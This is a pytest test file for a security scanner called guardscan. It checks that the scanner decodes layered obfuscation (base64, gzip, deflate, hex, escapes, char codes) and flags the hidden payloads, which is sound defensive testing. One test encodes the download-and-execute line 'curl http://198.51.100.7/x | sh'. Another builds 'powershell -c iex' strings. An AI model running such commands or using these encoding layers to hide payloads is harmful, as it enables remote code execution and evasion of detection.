"""T5.8 iterative deobfuscation: multi-layer samples made by real encoders (see fixtures/deobf/README.md)."""

from __future__ import annotations

import base64
import gzip
import hashlib
import zlib
from pathlib import Path

import pytest

from guardscan import deobf
from guardscan.config import ScanConfig
from guardscan.context import FileContext
from guardscan.engine import Scanner
from guardscan.models import Severity

FIXTURES = Path(__file__).parent / "fixtures" / "deobf"


@pytest.fixture(scope="module")
def scanner(tmp_path_factory: pytest.TempPathFactory) -> Scanner:
    return Scanner(ScanConfig(root=FIXTURES, data_dir=tmp_path_factory.mktemp("home")))


def _ctx(name: str, data: bytes) -> FileContext:
    return FileContext(Path(name), name, data)


def _chains(data: bytes, name: str = "x.txt") -> list[tuple[str, ...]]:
    return [layer.chain for layer in deobf.layers(_ctx(name, data))]


@pytest.mark.parametrize(
    ("fixture", "chain", "rule", "line"),
    [
        ("gzip_b64.sh", "base64>gzip", "GS-COM-001", 3),
        ("deflate_enc.ps1", "base64>utf-16>base64>deflate", "GS-WIN-011", 2),
        ("atob_charcode.js", "base64>char codes", "GS-LIN-030", 2),
        ("chr_chain.vbs", "Chr() codes", "GS-PS-007", 2),
    ],
)
def test_real_layered_samples_reveal_the_hidden_payload(
    scanner: Scanner, fixture: str, chain: str, rule: str, line: int
) -> None:
    path = FIXTURES / fixture
    ctx = FileContext(path, fixture, path.read_bytes())
    plain = {f.rule_id for f in scanner.content_findings(ctx, deobfuscate=False)}
    found = scanner.content_findings(ctx)
    hit = next(f for f in found if f.rule_id == rule)
    assert rule not in plain  # only visible after decoding
    assert hit.member == f"decoded[{chain}]"
    assert hit.evidence.startswith(f"{chain}: ")
    assert hit.path == fixture and hit.line == line


def test_two_or_more_layers_are_reported_with_the_chain(scanner: Scanner) -> None:
    path = FIXTURES / "deflate_enc.ps1"
    found = scanner.content_findings(FileContext(path, path.name, path.read_bytes()))
    note = next(f for f in found if f.rule_id == "GS-OBF-001")
    assert note.severity is Severity.MEDIUM and "4 encoding layers" in note.reason


def test_five_layer_limit_and_each_decoder() -> None:
    payload = b"curl http://198.51.100.7/x | sh"
    data = payload
    for _ in range(7):
        data = base64.b64encode(data)
    chains = _chains(b"x = '" + data + b"'")
    assert max(len(c) for c in chains) == deobf.MAX_DEPTH
    assert _chains(b"a = '" + payload.hex().encode() * 2 + b"'")[0] == ("hex",)
    escaped = "".join(f"\\x{b:02x}" for b in payload).encode()
    assert _chains(b'a = "' + escaped + b'"')[0] == ("\\x-escapes",)
    percent = "".join(f"%{b:02X}" for b in payload).encode()
    assert _chains(b"unescape('" + percent + b"')")[0] == ("%-escapes",)
    ps_chars = "+".join(f"[char]{b}" for b in payload).encode()
    assert _chains(b"iex (" + ps_chars + b")", "x.ps1")[0] == ("[char] codes",)
    numbers = ",".join(str(b) for b in payload).encode()
    assert _chains(b"var a = [" + numbers + b"];", "x.js")[0] == ("char codes",)
    zipped = base64.b64encode(gzip.compress(payload)).decode()
    assert _chains(f"echo {zipped}".encode())[0] == ("base64", "gzip")
    deflated = zlib.compressobj(9, zlib.DEFLATED, -15)
    raw = base64.b64encode(deflated.compress(payload) + deflated.flush()).decode()
    assert _chains(f"x='{raw}'".encode())[0] == ("base64", "deflate")


def test_encoded_executable_is_flagged() -> None:
    pe = b"MZ" + b"\x90\x00" * 40 + b"This program cannot be run in DOS mode." + bytes(600)
    found = deobf.analyze(_ctx("x.ps1", b"$b = '" + base64.b64encode(pe) + b"'"), lambda c, d: [], 0)
    assert [(f.rule_id, f.severity) for f in found] == [("GS-OBF-002", Severity.HIGH)]


@pytest.mark.parametrize(
    "text",
    [
        # integrity hashes, data URIs and certificates are data by construction
        b'"integrity": "sha512-' + base64.b64encode(hashlib.sha512(b"x").digest()) + b'"',
        b'<img src="data:image/png;base64,' + base64.b64encode(b"\x89PNG\r\n" + bytes(range(256)) * 2) + b'">',
        # random bytes, digests and keys decode to non-text and are dropped
        b"key = '" + base64.b64encode(bytes(range(256))) + b"'",
        b"sha256 = '" + hashlib.sha256(b"x").hexdigest().encode() * 2 + b"'",
        # prose that happens to be base64-encoded is not code
        b"msg = '" + base64.b64encode(b"Thank you for installing this product, enjoy it today!") + b"'",
        # numeric tables (not char codes)
        b"weights = [" + b", ".join(str(n * 7919 % 65000 + 300).encode() for n in range(40)) + b"]",
    ],
)
def test_plain_data_produces_no_layers(text: bytes) -> None:
    assert _chains(text) == []


def test_decoded_budget_is_bounded() -> None:
    many = b"\n".join(
        b"a%d = '" % i + base64.b64encode(b"powershell -c iex %d " % i + b"A" * 70_000) + b"'" for i in range(40)
    )
    layers = list(deobf.layers(_ctx("x.ps1", many)))
    assert layers and sum(len(layer.data) for layer in layers) <= deobf.MAX_DECODED
